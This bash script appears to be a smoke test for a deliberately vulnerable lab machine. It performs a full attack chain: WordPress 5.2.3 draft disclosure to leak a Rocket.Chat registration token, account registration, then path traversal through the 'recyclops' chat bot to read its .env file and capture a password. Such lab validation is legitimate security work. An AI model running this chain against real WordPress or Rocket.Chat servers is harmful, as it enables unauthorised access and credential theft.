#!/usr/bin/env bash
set -Eeuo pipefail

: "${TARGET_IP:?TARGET_IP is required}"
: "${RECOVERED_CREDENTIAL_FILE:?RECOVERED_CREDENTIAL_FILE is required}"

CI_USER='paperci'
CI_PASSWORD='PaperCi!2026'
REG_TOKEN='8qozr226AhkCHZdyY'
CHAT_HTTP='http://chat.office.paper'

headers=$(curl --noproxy '*' -sS -D - -o /dev/null "http://$TARGET_IP/")
printf '%s' "$headers" | grep -qi '^X-Backend-Server: office.paper'
echo '[smoke] default HTTP vhost header is correct'

wordpress=$(curl --noproxy '*' -fsS --resolve "office.paper:80:$TARGET_IP" http://office.paper/)
printf '%s' "$wordpress" | grep -q 'WordPress 5.2.3'
echo '[smoke] WordPress employee portal is reachable'

draft=$(curl --noproxy '*' -fsS --resolve "office.paper:80:$TARGET_IP" \
  'http://office.paper/?static=1&order=asc')
printf '%s' "$draft" | grep -Fq "http://chat.office.paper/register/$REG_TOKEN"
echo '[smoke] WordPress draft disclosure exposes the registration URL'

chat_info=$(curl --noproxy '*' -fsS --resolve "chat.office.paper:80:$TARGET_IP" \
  "$CHAT_HTTP/api/info")
printf '%s' "$chat_info" | jq -e '.version == "3.18.2"' >/dev/null

registration=$(curl --noproxy '*' -fsS --resolve "chat.office.paper:80:$TARGET_IP" \
  -H 'Content-Type: application/json' -X POST \
  --data "$(jq -cn --arg username "$CI_USER" --arg email "$CI_USER@office.paper" \
    --arg pass "$CI_PASSWORD" --arg name "Paper CI User" --arg secret "$REG_TOKEN" \
    '{username:$username,email:$email,pass:$pass,name:$name,secretURL:$secret}')" \
  "$CHAT_HTTP/api/v1/users.register")
printf '%s' "$registration" | jq -e '.success == true' >/dev/null

login=$(curl --noproxy '*' -fsS --resolve "chat.office.paper:80:$TARGET_IP" \
  -H 'Content-Type: application/json' -X POST \
  --data "$(jq -cn --arg user "$CI_USER" --arg password "$CI_PASSWORD" \
    '{user:$user,password:$password}')" \
  "$CHAT_HTTP/api/v1/login")
USER_ID=$(printf '%s' "$login" | jq -r '.data.userId // empty')
AUTH_TOKEN=$(printf '%s' "$login" | jq -r '.data.authToken // empty')
test -n "$USER_ID"
test -n "$AUTH_TOKEN"

dm=$(curl --noproxy '*' -fsS --resolve "chat.office.paper:80:$TARGET_IP" \
  -H "X-User-Id: $USER_ID" -H "X-Auth-Token: $AUTH_TOKEN" \
  -H 'Content-Type: application/json' -X POST \
  --data '{"username":"recyclops"}' "$CHAT_HTTP/api/v1/im.create")
ROOM_ID=$(printf '%s' "$dm" | jq -r '.room._id // .roomId // empty')
test -n "$ROOM_ID"

send_dm() {
  local body
  body=$(jq -cn --arg rid "$ROOM_ID" --arg msg "$1" '{message:{rid:$rid,msg:$msg}}')
  curl --noproxy '*' -fsS --resolve "chat.office.paper:80:$TARGET_IP" \
    -H "X-User-Id: $USER_ID" -H "X-Auth-Token: $AUTH_TOKEN" \
    -H 'Content-Type: application/json' -X POST \
    --data "$body" "$CHAT_HTTP/api/v1/chat.sendMessage" >/dev/null
}

BOT_MESSAGE=''
wait_for_bot_reply() {
  local needle="$1"
  local history=''
  for attempt in $(seq 1 45); do
    history=$(curl --noproxy '*' -fsS --resolve "chat.office.paper:80:$TARGET_IP" \
      -H "X-User-Id: $USER_ID" -H "X-Auth-Token: $AUTH_TOKEN" \
      "$CHAT_HTTP/api/v1/im.history?roomId=$ROOM_ID&count=50")
    if printf '%s' "$history" | jq -e --arg needle "$needle" \
      '.messages[]? | select(.u.username == "recyclops" and (.msg | contains($needle)))' >/dev/null; then
      BOT_MESSAGE=$(printf '%s' "$history" | jq -r --arg needle "$needle" \
        '.messages[]? | select(.u.username == "recyclops" and (.msg | contains($needle))) | .msg' | tail -n 1)
      return 0
    fi
    sleep 1
  done
  echo "[smoke] Recyclops did not return marker: $needle" >&2
  return 1
}

send_dm 'list'
wait_for_bot_reply 'sale_2'
echo '[smoke] Recyclops directory listing works'

send_dm 'file ../hubot/package.json'
wait_for_bot_reply 'paper-recyclops'
echo '[smoke] Recyclops reads the actual Hubot package manifest'

send_dm 'file ../hubot/.env'
wait_for_bot_reply 'ROCKETCHAT_PASSWORD='
RECOVERED_PASSWORD=$(printf '%s\n' "$BOT_MESSAGE" \
  | sed -n 's/^export ROCKETCHAT_PASSWORD=//p' | head -n 1 \
  | sed "s/^['\"]//; s/['\"]$//")
test -n "$RECOVERED_PASSWORD"
mkdir -p "$(dirname "$RECOVERED_CREDENTIAL_FILE")"
umask 077
printf '%s' "$RECOVERED_PASSWORD" > "$RECOVERED_CREDENTIAL_FILE"
chmod 0600 "$RECOVERED_CREDENTIAL_FILE"
unset RECOVERED_PASSWORD BOT_MESSAGE
echo '[smoke] Recyclops exposed its real configuration; credential captured without printing it'

send_dm 'file ../user.txt'
wait_for_bot_reply 'Access denied.'
echo '[smoke] Unix file permissions prevent Recyclops from reading Dwight private files'

echo '[smoke] HTTP, WordPress, Rocket.Chat and Recyclops traversal checks passed'
